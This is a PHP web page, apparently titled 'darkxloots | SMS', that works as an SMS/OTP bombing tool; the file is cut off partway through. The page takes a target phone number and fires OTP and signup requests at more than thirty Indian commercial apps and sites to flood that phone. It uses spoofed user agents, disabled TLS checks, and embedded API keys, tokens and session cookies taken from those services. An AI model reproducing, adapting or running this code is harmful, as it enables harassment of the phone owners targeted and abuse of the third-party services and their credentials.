<!DOCTYPE html> 
<html lang="en"> 
<head> 
  <title>darkxloots | SMS</title> 
  <meta charset="UTF-8"> 
  <meta name="viewport" content="width=device-width, initial-scale=1"> 
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.0.0/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-wEmeIV1mKuiNpC+IOBjI7aAzPcEZeedi5yW5f2yOq55WWLwNGmvvx4Um1vskeMj0" crossorigin="anonymous"> 
  <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script> 
  <script src="https://maxcdn.bootstrapcdn.com/bootstrap/3.4.1/js/bootstrap.min.js"></script> 
   
  <link rel="stylesheet" type="text/css" href="main.css"> 
</head> 
<style> 
    body{ 
 
        background: black; 
} 
html{ 
    word-wrap: break-word; 
} 
.form-control{ 
  width:90%; 
  } 
.alert,input{ 
        width:90%; 
  max-width: 450px; 
} 
fieldset 
{ 
  background-color:#93d2d2; 
  max-width:500px; 
  padding:16px;  
  border-radius: 150px; 
} 
hr { 
  margin-top: 1rem; 
  margin-bottom: 1rem; 
  border: 0; 
  color: white; 
  border-top: 1px solid rgba(0, 0, 0, 0.1); 
} 
</style> 
<body><script>timeLeft = 5; 
 
function countdown() { 
 timeLeft--; 
 document.getElementById("seconds").innerHTML = String( timeLeft ); 
 if (timeLeft > 0) { 
  setTimeout(countdown, 1000); 
 } 
}; 
 
setTimeout(countdown, 1000); 
</script> 
 
</div><br><center><font color='bule'><h1 colour=white>WHATSAPP SMS</h1></font><hr><center></html>

	


<?php
error_reporting(0);
if(!isset($_GET['SUBMIT'])){
$User_Agent=$_SERVER[ 'HTTP_USER_AGENT' ];
$file=file_get_contents("tk.json");
echo 'Totally Sent  :- '.$file.'';
echo "<hr>";

  echo'
  <form method="get" action="">
 <input name="text" class="form-control" type="hidden" value="DARKxLOOT"placeholder="Message" required><br>
 <input name="numb" autocomplete="off" class="form-control" type="number" placeholder="Number" required><br>
 <input name="access"  class="form-control" type="text" value="KSA"placeholder="Access KEY" required><br>
 <input type="submit" name="SUBMIT" class="btn btn-success value="SEND"></form>';}
 
if(isset($_GET['SUBMIT'])){
$access=$_GET['access'];
if($access=="KSA")
{
$number=$_GET['numb'];
$msg=$_GET['text'];
error_reporting(0);
function RandomString($length) { 
  $characters = '0123456789abcdefghijklmnopqrstuvwxyz'; 
  $charactersLength = strlen($characters); 
  $randomString = ''; for ($i = 0; $i < $length; $i++) { $randomString .= $characters[rand(0, $charactersLength - 1)]; } return $randomString; }
  
function substring($string, $start, $end){
    $string = ' ' . $string;
    $ini = strpos($string, $start);
    if ($ini == 0) return '';
    $ini += strlen($start);
    $len = strpos($string, $end, $ini) - $ini;
    return substr($string, $ini, $len);
}
$User_Agent=file_get_contents('https://generate-name.net/user-agent');
$User_Agent=explode('<td>1</td>
<td class="name" title="Click to copy First Name">',$User_Agent)[1];
$User_Agent=explode('</td>',$User_Agent)[0];
$ip=long2ip(mt_rand());
function ksa($url,$data,$headers,$method,$hs){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $method);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_HEADER, $hs);
curl_setopt($ch, CURLOPT_ENCODING, 'gzip');  
$output = curl_exec ($ch);
return $output;
}



$url1="https://www.gimbooks.com/v2/sign_up/";
$data1='username='.$number.'&company_name=&password=Zxcvbnm%40786&refer_code=&country=INDIA&sso_username=&sso_payload=&referral_url=';
$headers1=array('Host: www.gimbooks.com',
'user-agent:okhttp/4.9.0',
'language: en',
'accept-language: en-IN',
'version-code:405',
'platform:1',
'accept-encoding: gzip',
'content-type: application/x-www-form-urlencoded',
'content-length: '.strlen($data1).'',
'accept-encoding: gzip');
$responce=ksa($url1,$data1,$headers1,'POST','0');



$url2="https://tu41kzycck.execute-api.ap-south-1.amazonaws.com/v1/otp/send";
$data2='{"phone":"'.$number.'"}';
$headers2=array('Host: tu41kzycck.execute-api.ap-south-1.amazonaws.com',

'user_id:-1',
'user-agent:okhttp/3.12.13',
'language: en',
'accept-language: en-IN',
'x-phonemake:Realme,Realme 6 Pro',
'x-ipaddress:157.51.159.233',
'x-appid:com.betteropinions.prod',
'x-uniqueid:8671de54-3e0b-4f41-9e0c-b6d8177a5503',
'x-deviceid:b314cb02f28hje28,IufWtZwXcyVdso+IwqQ4tAopD1yoCD3CGxzL4GutTtI=?',
'x-platform:Android',
'x-appversion:2.0.1',
'accept-encoding: gzip',
'x-deviceos:Android,12',
'content-type: application/x-www-form-urlencoded',
'content-length: '.strlen($data2).'',
'accept-encoding: gzip');
$responce=ksa($url2,$data2,$headers2,'POST','0');


$url3 = "https://aws-south.siply.in/cqmoneyuser/api/v1/cqmoneyuser/registerLoginUser";
 
 $data3 = '{"mobileNumber":"'.$number.'","country_code":"91","signature":"bahijan/ksa"}';
 
 $headers3 = array('Host: aws-south.siply.in','content-length: 75','accept-language:        en-GB,en-US;q=0.9,en;q=0.8','user-agent: Dart/2.14 (dart:io)','content-type: application/x-www-form-urlencoded',' charset=UTF-8','origin: https://www.aws-south.siply.in','connection: Keep-Alive',
'x-api-key:Q5DCyiJEq01eySucfOODk6znkKAbbvyO5bJ2IrJE',); $responce=ksa($url3,$data3,$headers3,'POST','0');



$url4 = "https://api.countrydelight.in/api/auth/new_request_otp/?format=json";
 
 $data4 = '{"device":"Android","mobile_no":"'.$number.'","new_user":false}';
 
 $headers4 = array('Host: api.countrydelight.in','content-length: 62','accept-language: en-GB,en-US;q=0.9,en;q=0.8','user-agent: okhttp/4.9.1','content-type: application/json; charset=UTF-8','origin: https://www.api.countrydelight.in','accept-encoding: gzip, deflate, br');
 $responce=ksa($url4,$data4,$headers4,'POST','0');



$url5 = "https://sharpapp.sharploan518.com/sharploan/api/normal/sharp/loan/validate/sendOPT";
 
 $data5 = '{"cptCodeType":"2","phoneNumber":"'.$number.'","cptType":"2","cptCode":""}';
 
 $headers5 = array('Host: sharpapp.sharploan518.com','content-length: 73','accept-language: en-GB,en-US;q=0.9,en;q=0.8','user-agent: okhttp/4.9.0','content-type: application/json; charset=UTF-8','origin: https://www.sharpapp.sharploan518.com','productname:sharp','connection: Keep-Alive','produid:SHAF');
 $responce=ksa($url5,$data5,$headers5,'POST','0');
 
 
 $url6="https://www.namniart.in/services/user/signup";
$data6='email=&name=&phone='.$number.'';
$headers6=array('Host: www.namniart.in',
'user-agent:okhttp/4.9.1',
'language: en',
'accept-language: en-IN',
'platform:android',
'version-name:9.2.7.3',
'version-code:296 ',
'os:31',
'accept-encoding: gzip',
'content-type: application/x-www-form-urlencoded',
'content-length: '.strlen($data6).'',
'accept-encoding: gzip');
$responce=ksa($url6,$data6,$headers6,'POST','0');


    $url7="https://api2.grofers.com/v2/accounts/";
    
$data7='user_phone='.$number.'&build_variant=release ';
$headers7=array('Host: api2.grofers.com',
'user-agent:okhttp/4.8.0',
'language: en',
'accept-language: en-IN',
'app_client:consumer_android ',
'app_version:80120601',
'device_id: '.substr(md5($number),0,16).'',
'registration_id:dJ_oEHyISmWQZp1-5u3GGf:APA91bFVUm-04XWwAjfMlfPrUaXqVaHzYq0GHTe6PtV26cVrILUWsRgaf39LlAct2g_PrqbB8ajvGwF9dCrLAhyZg_dXoqeg7vqzUAwvL74wCOh6EqQBVfDDPwZoyawLTPe2ebU1__f6',
'lon:77.2286075',
'auth_key:8b3ab060bc68217145d32d46a0c8ba94aa71901a0f2086ca06db758064406f10',
'rn_bundle_version:1008003037',
'cookie:__cfruid=452cf507059f6399a62927afce5034a0cd792e15-1644313089; path=/; domain=.grofers.com; HttpOnly; Secure; SameSite=None',
'content-type: application/x-www-form-urlencoded',
'content-length: '.strlen($data7).'',
'accept-encoding: gzip');
$responce=ksa($url7,$data7,$headers7,'POST','0');



$url8="https://api.1knetworks.com/customer/v1/send-otp";
    
$data8='mobile='.$number.'';
$headers8=array('Host: api.1knetworks.com',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data8).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number8),0,16).'',

'');
$responce=ksa($url8,$data8,$headers8,'POST','0');


$url9="https://api.freeup.app/aa007/v1/getLoginCode";
    
$data9='{"mobile":"+91'.$number.'"}';
$headers9=array('Host: api.freeup.app',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data9).'',
'accept-encoding: gzip',
'x-device-id: '.substr(md5($number9),0,16).'',
'x-platform: Realme 8 Pro,Android 11',
'x-app-version: 0.9.60',

'authorization: Bearer');
$responce=ksa($url9,$data9,$headers9,'POST','0');


$url10="https://appsecurity.naturesbasket.co.in/ekstopwebapis.asmx/UserOTPDetails";
    
$data10='uid=0&privateKey=0&pKey=ASDB%25%23EWISL%40%23%21&mobileno='.$number.'';
$headers10=array('Host: appsecurity.naturesbasket.co.in',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data10).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'',
'',
'');
$responce=ksa($url10,$data10,$headers10,'POST','0');



$url11="https://qtalk.in/users/v1/sendOtp";
    
$data11='{"countryCode":"+91","number":'.$number.'}';
$headers11=array('Host: qtalk.in',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data11).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'x-android-client-version:202055',
'content-type:application/json; charset=UTF-8',
'');
$responce=ksa($url11,$data11,$headers11,'POST','0');




$url12="https://2factor.in/API/V1/d116d183-ef85-11eb-8089-0200cd936042/SMS/'.$number.'/AUTOGEN";
    
$data12='';
$headers12=array('host: 2factor.in',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data12).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',
'');
$responce=ksa($url12,$data12,$headers12,'POST','0');



$url13="https://api.1mg.com/api/v6/create_token";
    
$data13='{"otp_on_call":false,"number":"'.$number.'"}';
$headers13=array('host: api.1mg.com',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data13).'',
'accept-encoding: gzip',
'x-device-id: '.substr(md5($number),0,16).'',

'accept:application/json',
'x-access-key:1mg_client_access_key',
'x-platform:Android-13.8.1',
'x-os-version:12',
'x-visitor-id:ab5277bf-18ea-4c53-cc22-5951f35b3721_acce55_1644337129');
$responce=ksa($url13,$data13,$headers13,'POST','0');


$url14="https://glowroad.com/api/generateotp";
    
$data14='{"country":"IN","dialCode":"91","hasCode":"UMhncSsgp+6","isResend":false,"mobile":"'.$number.'"}';
$headers14=array('host: glowroad.com',
'Content-Type: application/json; charset=UTF-8',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data14).'',
'accept-encoding: gzip',
'did: '.substr(md5($number),0,16).'',
'apiVersion: 5',
'appVersion: 3.1.9',
'LQVersionCode: 272',
'');
$responce=ksa($url14,$data14,$headers14,'POST','0');


$url15 = "https://api.cloud.altbalaji.com/accounts/mobile/verify";
$data15 = '{"country_code":"91","exp":1604654116288,"phone_number":"'.$number.'","platform":"android"}';
$headers15 = array("X-API-KEY: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ik1TalA5OXV4OGhLazFrS1UifQ.eyJiIjp7fSwiYyI6e30sImQiOnt9LCJlIjp7fSwiZiI6e30sImciOnt9LCJhIjpbInN0YXRpYy5jbG91ZC5hbHRiYWxhamkuY29tIiwiY2RuLmNsb3VkLmFsdGJhbGFqaS5jb20iLCJhcGkuY2xvdWQuYWx0YmFsYWppLmNvbSIsInBheW1lbnQuY2xvdWQuYWx0YmFsYWppLmNvbSIsImdlby5jbG91ZC5hbHRiYWxhamkuY29tIl19.XkrOjOB9OtN9-CjbTUO_6vBZF-aEoSOy5rqAY2Id-to","Content-Type: application/json; charset=UTF-8","Content-Length: 90","Host: api.cloud.altbalaji.com","Connection: Keep-Alive","User-Agent: okhttp/3.12.7");
$responce=ksa($url15,$data15,$headers15,'POST','0');


$url16 = "https://unacademy.com/api/v3/user/user_check/";
$data16 = '{"phone":"'.$number.'","country_code":"IN","otp_type":1,"email":"","send_otp":true,"is_un_teach_user":false}';
$headers16 = array("content-length: 107","accept: */*","authorization: Bearer undefined","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36","content-type: application/json","origin: https://unacademy.com","sec-fetch-site: same-origin","sec-fetch-mode: cors","sec-fetch-dest: empty","referer: https://unacademy.com/login","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8","cookie: _gcl_aw=GCL.1604629395.CjwKCAiA4o79BRBvEiwAjteoYNsW0hrzHYr7GYYYXTrHO_sWEqCJYQ0vsCmUIdIpDzWgDg7Q1ulE8BoCAaMQAvD_BwE","cookie: _gcl_au=1.1.851080091.1604629395","cookie: source=google","cookie: _fbp=fb.1.1604629396837.770222746","cookie: loginRoute=%2F","cookie: mp_535208d541f9b5935ef91a365b0439e1_mixpanel=%7B%22distinct_id%22%3A%20%221759b5d75e630-044f037383d1fd-8472f09-5f070-1759b5d75e74f%22%2C%22%24device_id%22%3A%20%221759b5d75e630-044f037383d1fd-8472f09-5f070-1759b5d75e74f%22%2C%22%24search_engine%22%3A%20%22google%22%2C%22utm_source%22%3A%20%22google%22%2C%22utm_medium%22%3A%20%22cpc%22%2C%22utm_campaign%22%3A%20%221944493080%22%2C%22utm_content%22%3A%20%22%7Bcontent%7D%22%2C%22utm_term%22%3A%20%22unacademy%22%2C%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.google.com%2F%22%2C%22%24initial_referring_domain%22%3A%20%22www.google.com%22%2C%22Platform%22%3A%20%22Desktop%22%7D","cookie: anonymous_session_id=2fdc2b17-81e4-40cb-9540-4ee6a3a5bd0f","cookie: lux_uid=160462939894937639","cookie: _ga=GA1.2.590524895.1604629399","cookie: _gid=GA1.2.556748986.1604629399","cookie: _gat=1","cookie: _anonymous_id=L-863");
$responce=ksa($url16,$data16,$headers16,'POST','1');


$url17 = "https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber='.$number.'&newOtp=true";
$data17 = "";
$headers17 = array("Connection: keep-alive","User-Agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36","Accept: */*","Origin: https://www.confirmtkt.com","Sec-Fetch-Site: same-site","Sec-Fetch-Mode: cors","Sec-Fetch-Dest: empty","Referer: https://www.confirmtkt.com/","Accept-Encoding: gzip, deflate, br");
$responce=ksa($url17,$data17,$headers17,'POST','0');



$url18 = "https://m.snapdeal.com/sendOTP";
$data18 = 'mobileNumber='.$number.'&purpose=LOGIN_WITH_MOBILE_OTP';
$headers18 = array("content-length: 53","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.110 Mobile Safari/537.36","content-type: application/x-www-form-urlencoded; charset=UTF-8","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8","cookie: SCOUTER=z5kb9d8vqv0p5m","cookie: JSESSIONID=E6EF4B1CD4A4282346CFE1AF42821FA8","cookie: versm=v1","cookie: u=160463156214699309","cookie: deviceos=android","cookie: sd.zone=Z3","cookie: xg=eyJ3YXAiOnsiY3BkcCI6ImZhbHNlIiwic2RhdGEiOiIwIiwiY3IiOiIxIiwicG92IjoidHJ1ZSJ9LCJwcyI6eyJieWJ0dG5ic3QiOiJDIiwic3BfaW5jbCI6InRydWUiLCJzcF9zbGFiIjoiRSIsInVybCI6IkQ1In0sInNjIjp7Im1sIjoiMyIsImNvZF9iIjoiZmFsc2UiLCJkYV9hcyI6InZlcjIiLCJzaGlwcGluZ19pbnRlcnZhbCI6ImxzdG1fMjUifSwiY21zIjp7ImRlZl9pbWciOiJHIiwidm4iOiIwIn0sInVpZCI6eyJndWlkIjoiNGE4ZjkyZWMtODE4OC00M2UzLWIwYzctYmJmNzRjMzUzMzM4In19fHwxNjA0NjMzMzYyMTUw","cookie: xc=eyJ3YXAiOnsiY3BkcCI6ImZhbHNlIiwic2RhdGEiOiIwIiwiY3IiOiIxIiwicG92IjoidHJ1ZSJ9LCJwcyI6eyJieWJ0dG5ic3QiOiJDIiwic3BfaW5jbCI6InRydWUiLCJzcF9zbGFiIjoiRSIsInVybCI6IkQ1In0sInNjIjp7Im1sIjoiMyIsImNvZF9iIjoiZmFsc2UiLCJkYV9hcyI6InZlcjIiLCJzaGlwcGluZ19pbnRlcnZhbCI6ImxzdG1fMjUifSwiY21zIjp7ImRlZl9pbWciOiJHIiwidm4iOiIwIn19","cookie: alps=tst1","cookie: splash=true","cookie: lt=utm_source%3DSEO%7Cutm_content%3Dnull%7Cutm_medium%3Dnull%7Cutm_campaign%3Dnull%7Cref%3Dnull%7Cutm_term%3Dnull%7C","cookie: _fbp=fb.1.1604631608137.344716956","cookie: cto_bundle=VSdeQ185djhodXp5TjMwQmdGb3BEbTRpcXd3dFJRSVlzOWpUNzBCU2d1bUMlMkZvMk9PaCUyRnJESTU2VW9KbVhOQzVRWVdhQ3BJVkhaeGYyc3FGdlM4eHQlMkZnWmVkc3ZZZWlMJTJCJTJCVm1SeXU1ZjBOcG8lMkZmN0huZkNDZFVLdmVFOW9Nc284ZzEzeXFCOGlzcHNuYUlrcmdBMVdCTjhVRkElM0QlM0Q","cookie: G_ENABLED_IDPS=google","cookie: Megatron=!5lvnyesNmtr+8Bx1caDpeSf3baO/uVCNTvxQvUH7DwPjMDQIHpI8gyPVnmYmC4qphoiDiUKRKSZgDtU=");
$responce=ksa($url18,$data18,$headers18,'POST','1');

$url19 = "https://api.khatabook.in/v1/auth/request-otp";
$data19 = '{"country_code":"+91","phone":"'.$number.'","app_signature":"Jc/Zu7qNqQ2"}';
$headers19 = array("content-length: 73","save-data: on","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.110 Mobile Safari/537.36","content-type: application/json","accept","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8");

$responce=ksa($url19,$data19,$headers19,'POST','1');


$url20 = "https://login.housing.com/api/v2/send-otp";
$data20 = '{"phone":"'.$number.'","country_url_name":"in","source":"android","ga_id":"ecf97fc4a7acdf9f"}';
$headers20 = array("user-agent: RN/android","app_name: com.locon.housing","app_version: 12.8.11.43297","js_bundle_version: 2.6.9",'client_id:'.substr(md5($number),0,16).'',"x-requested-with: XMLHttpRequest","content-type: application/json","content-length: 92","accept-encoding: gzip");
$responce=ksa($url20,$data20,$headers20,'POST','0');


$url21 = "https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile='.$number.'";
$data21 = "";
$headers21 = array("accept-encoding: gzip");

$responce=ksa($url21,$data21,$headers21,'POST','0');

$url22 = "https://apiv2.shiprocket.in/v1/app/auth/957820/otp/send";
$data22 = '{"mobile":"'.$number.'"}';
$headers22 = array("user-agent: Android","x-os: android","x-app-version: 3.1.3","x-device: Realme RMX1851","content-type: application/json; charset=UTF-8","content-length: 23","accept-encoding: gzip");
$responce=ksa($url22,$data22,$headers22,'POST','0');


$url23 = "https://www.swiggy.com/mapi/auth/signin-check";
$data23 = '{"mobile":"'.$number.'","_csrf":"YRK4Ju1VbwpI-1Rv7gS06A3nAeh7nYmnrIgKshwA"}';
$headers23 = array("content-length: 74","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36","content-type: application/json","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8","cookie: __cfduid=d243e806fc0e8af6c36720a4316c881a71604711406","cookie: __SW=mSy2zM27D1GKJcpD_BGbDxqaIf7UH18J","cookie: _guest_tid=e6d8b5a4-58f6-4dd7-8d0e-0f35e7c93460","cookie: _device_id=296fd34c-62ac-41f6-a45c-1850a75d24bb","cookie: _sid=q1i85502-c778-480a-a44d-18947c34f0b3","cookie: __cf_bm=4eeb2a6d9b2405a0958c4bb122bf33e27dbf1f23-1604711406-1800-AaKdoCEnVR+cCD5Q4cj0h0koBTHKeDzHq62oM3BP2WVjFInHeKxLIl4PI+9vhVCvw6h6EltX61Q3YWrVQ9hT7o4=","cookie: _gcl_au=1.1.465327798.1604711407","cookie: AMP_TOKEN=%24NOT_FOUND","cookie: _ga=GA1.2.458934504.1604711409","cookie: _gid=GA1.2.502319692.1604711409","cookie: _gat_UA-53591212-9=1");

$responce=ksa($url23,$data23,$headers23,'POST','1');



$url24="https://app.prod.callkisan.com/Generate_Login_OTP";
 
$data24='{"ApiKey":"c6a8f549-4501-432d-8fbe-6a7016e9dc3c","PhoneNumber":"'.$number.'","CountryCode":"+91","hashcode":"FU*k"}';

$headers24=array('Host: app.prod.callkisan.com','origin:http://localhost','user-agent: '.$User_Agent.'okhttp/4.9.1','','','language: en','accept-language: en-IN','timestamp: '.time().'','','accept: application/json','','deviceuid:'.substr(md5($number),0,16).'','content-type: application/json; charset=UTF-8','content-length: '.strlen($data24).'','accept-encoding: gzip');
$responce=ksa($url24,$data24,$headers24,'POST','0');

   
$url25="https://api.tendercuts.in/otp/v2/generate/";
    
$data25='{"mobile":"'.$number.'","otp_mode":"SIGNUP"}';
$headers25=array('host: api.tendercuts.in',
'',
'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data25).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',

'x-requested-with:com.tendercuts.app',
'referer:http://localhost/',
'origin:http://localhost',
'content-type:application/json',
'sec-fetch-site:cross-site',
'sec-fetch-mode:cors',
'sec-fetch-dest:empty');
$responce=ksa($url25,$data25,$headers25,'POST','1');


$url26="https://production.apna.co/api/userprofile/v1/otp/";
    
$data26='{"hash_type":"play_store","phone_number":"91'.$number.'","request_id":"HrAZE_1644393669441","retries":0}';
$headers26=array('host: production.apna.co',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data26).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',

'Content-Type:application/json; charset=UTF-8'

);
$responce=ksa($url26,$data26,$headers26,'POST','0');
 
$url27 = "https://marketing.tllms.com/elearn/api/v4/authentications/request_otp";
 
 $data27 = '{"mobile":"+91-'.$number.'","type":"register"}';
 
 $headers27 = array(
 'marketing.tllms.com',
 'Content-Length: 45',
 'Connection: Keep-Alive',
 'User-Agent: okhttp/3.14.9',
 'Content-Type: application/json, charset=UTF-8',
'x-tnl-appversion: 9392','x-tnl-deviceos: android','x-tnl-appid: 1','x-tnl-features: quizzo;v=2,search;v=2,player;v=4');
 $responce=ksa($url27,$data27,$headers27,'POST','0');


$url28 = "https://api.cloud.altbalaji.com/accounts/mobile/verify";
$data28 = '{"country_code":"91","exp":1604654116288,"phone_number":"'.$number.'","platform":"android"}';
$headers28 = array('X-API-KEY: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ik1TalA5OXV4OGhLazFrS1UifQ.eyJiIjp7fSwiYyI6e30sImQiOnt9LCJlIjp7fSwiZiI6e30sImciOnt9LCJhIjpbInN0YXRpYy5jbG91ZC5hbHRiYWxhamkuY29tIiwiY2RuLmNsb3VkLmFsdGJhbGFqaS5jb20iLCJhcGkuY2xvdWQuYWx0YmFsYWppLmNvbSIsInBheW1lbnQuY2xvdWQuYWx0YmFsYWppLmNvbSIsImdlby5jbG91ZC5hbHRiYWxhamkuY29tIl19.XkrOjOB9OtN9-CjbTUO_6vBZF-aEoSOy5rqAY2Id-to','Content-Type: application/json; charset=UTF-8','Content-Length: 90','Host: api.cloud.altbalaji.com','Connection: Keep-Alive','User-Agent: okhttp/3.12.7');
$responce=ksa($url28,$data28,$headers28,'POST','0');

 $url29="https://www.freshtohome.com/xmlconnect/otplogin/sendOtp/mobile/'.$number.'/appid/undefined/source/mobileweb/?v";
$data29="";
$headers29 = array(
'Host: www.freshtohome.com',
 'Connection: keep-alive',
'Cache-Control: max-age=0',
 'Save-Data: on',
'Upgrade-Insecure-Requests: 1',
 'Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36',
 'Referer: https://www.freshtohome.com/mobile/app/home',
 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
 'Accept-Encoding: gzip, deflate, br',
 'Accept-Language: en-GB,en-US;q=0.9,en;q=0.8',
 'Cookie: terms=true; __test=61b6544362d0ad7404ced93486902bfc');
$responce=ksa($url29,$data29,$headers29,'POST','1');

$url30="https://api.jeet11.com:443/account-service/external/v1.0.0/sendOtp";

$data30='{
    "phoneNo":"'.$number.'",
    "countryAreaCode":"91",
    "language":"English"
}';
$headers30 = array( 'Content-Type: application/json;charset=UTF-8','User-Agent: Mozilla/5.0 (Linux; Android 8.1.0; CPH1853 Build/OPM1.171019.026) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/68.0.3440.91 Mobile Safari/537.36',
'Host: api.jeet11.com',
'Referer: https://www.jeet11.com/login?refCode=$refer&referrer=whatsapp',
'Connection: Keep-Alive');
$responce=ksa($url30,$data30,$headers30,'POST','0');


$url31 = "https://api.lenskart.com/v2/customers/sendOtp";
$data31 = '{"telephone":"'.$number.'"}';
$headers31 = array("content-length: 26","accept: application/json, text/plain, */*","cache-control: no-cache, no-store","x-session-token: ce5ed98f-d035-489f-95e3-97bad6535896","x-b3-traceid: 991604589894560","x-api-client: mobilesite","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36","content-type: application/json;charset=UTF-8","origin: https://www.lenskart.com","sec-fetch-site: same-site","sec-fetch-mode: cors","sec-fetch-dest: empty","referer: https://www.lenskart.com/","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8");
$responce=ksa($url31,$data31,$headers31,'POST','1');


$url32 = "https://unacademy.com/api/v3/user/user_check/";
$data32 = '{"phone":"'.$number.'","country_code":"IN","otp_type":1,"email":"","send_otp":true,"is_un_teach_user":false}';
$headers32 = array("content-length: 107","accept: */*","authorization: Bearer undefined","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36","content-type: application/json","origin: https://unacademy.com","sec-fetch-site: same-origin","sec-fetch-mode: cors","sec-fetch-dest: empty","referer: https://unacademy.com/login","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8","cookie: _gcl_aw=GCL.1604629395.CjwKCAiA4o79BRBvEiwAjteoYNsW0hrzHYr7GYYYXTrHO_sWEqCJYQ0vsCmUIdIpDzWgDg7Q1ulE8BoCAaMQAvD_BwE","cookie: _gcl_au=1.1.851080091.1604629395","cookie: source=google","cookie: _fbp=fb.1.1604629396837.770222746","cookie: loginRoute=%2F","cookie: mp_535208d541f9b5935ef91a365b0439e1_mixpanel=%7B%22distinct_id%22%3A%20%221759b5d75e630-044f037383d1fd-8472f09-5f070-1759b5d75e74f%22%2C%22%24device_id%22%3A%20%221759b5d75e630-044f037383d1fd-8472f09-5f070-1759b5d75e74f%22%2C%22%24search_engine%22%3A%20%22google%22%2C%22utm_source%22%3A%20%22google%22%2C%22utm_medium%22%3A%20%22cpc%22%2C%22utm_campaign%22%3A%20%221944493080%22%2C%22utm_content%22%3A%20%22%7Bcontent%7D%22%2C%22utm_term%22%3A%20%22unacademy%22%2C%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.google.com%2F%22%2C%22%24initial_referring_domain%22%3A%20%22www.google.com%22%2C%22Platform%22%3A%20%22Desktop%22%7D","cookie: anonymous_session_id=2fdc2b17-81e4-40cb-9540-4ee6a3a5bd0f","cookie: lux_uid=160462939894937639","cookie: _ga=GA1.2.590524895.1604629399","cookie: _gid=GA1.2.556748986.1604629399","cookie: _gat=1","cookie: _anonymous_id=L-863");

$responce=ksa($url32,$data32,$headers32,'POST','1');



 $url33 = "https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin?ts=1604630691654";
$data33 = '{"phoneNumber":"'.$number.'","AuthorizedFor":"3","Resend":"false"}';
